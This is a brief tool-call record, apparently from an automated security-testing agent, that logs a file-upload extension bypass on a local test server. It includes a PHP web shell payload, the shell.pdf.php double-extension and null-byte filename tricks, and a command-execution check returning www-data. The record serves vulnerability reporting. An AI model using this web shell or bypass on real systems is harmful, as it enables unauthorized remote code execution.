# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, persist file upload bypass risk record","directly_call_identifier":"upload_bypass_risk","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"上传响应: File is successfully uploaded to /uploaded_invoices/\n执行验证: GET /uploaded_invoices/shell.pdf.php?cmd=id -\u003e uid=33(www-data) gid=33(www-data) groups=33(www-data)\n校验逻辑: 服务端对 shell.php 返回 'Upload failed. Allowed file types: pdf'，对 shell.pdf.php/shell.php.pdf/shell.php%00.pdf 均返回成功","parameter":"invoice (multipart file field)","payload":"文件名 shell.pdf.php，内容 \u003c?php system($_GET[\"cmd\"]); ?\u003e，Content-Type: application/pdf","severity":"high","summary":"upload.php 接口服务端仅检查文件名中是否包含 .pdf 子串（非严格扩展名白名单），攻击者可使用 shell.pdf.php 等双扩展名文件名通过校验。上传目录 /uploaded_invoices/ 开启 Apache 目录索引且 .php 文件被 PHP 解析执行，导致任意文件写入转化为远程代码执行。","target":"http://127.0.0.1:32799/upload.php","title":"文件上传扩展名校验绕过导致任意文件写入 / File Upload Extension Bypass","type":"file-upload"}}
```

